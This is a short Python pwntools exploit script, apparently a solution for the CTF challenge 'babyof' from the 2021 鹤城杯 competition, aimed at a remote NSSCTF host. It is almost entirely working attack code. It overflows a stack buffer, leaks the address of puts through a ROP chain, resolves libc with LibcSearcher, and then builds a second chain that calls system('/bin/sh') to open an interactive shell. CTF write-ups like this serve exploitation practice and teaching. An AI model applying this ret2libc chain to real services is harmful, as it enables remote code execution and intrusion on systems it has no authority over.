from LibcSearcher import *
from pwn import *

context(os = 'linux', arch = 'amd64', log_level = 'debug')

p = remote('node4.anna.nssctf.cn', '29207')
elf = ELF(r'E:\ctf\pwn\[2021 鹤城杯]babyof\babyof')
ret_ = 0x400506
pop_rdi_ = 0x400743
puts_plt = elf.plt['puts']
puts_got = elf.got['puts']
sub_ = 0x400632

payload = flat(b'a' * (0x40 + 0x8), p64(pop_rdi_), p64(puts_got), p64(puts_plt), p64(sub_))

p.sendlineafter(b'?\n', payload)
puts_libc = u64(p.recvuntil('\x7f')[-6:].ljust(8, b'\x00'))
print(hex(puts_libc))

libc = LibcSearcher('puts', puts_libc) # libc6_2.27-3ubuntu1.3_amd64

libc_base = puts_libc - libc.dump('puts')
system_libc = libc_base + libc.dump('system')
str_bin_sh_libc = libc_base + libc.dump('str_bin_sh')
payload2 = flat(b'a' * (0x40 + 0x8), p64(ret_), p64(pop_rdi_), p64(str_bin_sh_libc), p64(system_libc))

p.sendlineafter(b'?\n', payload2)
p.interactive()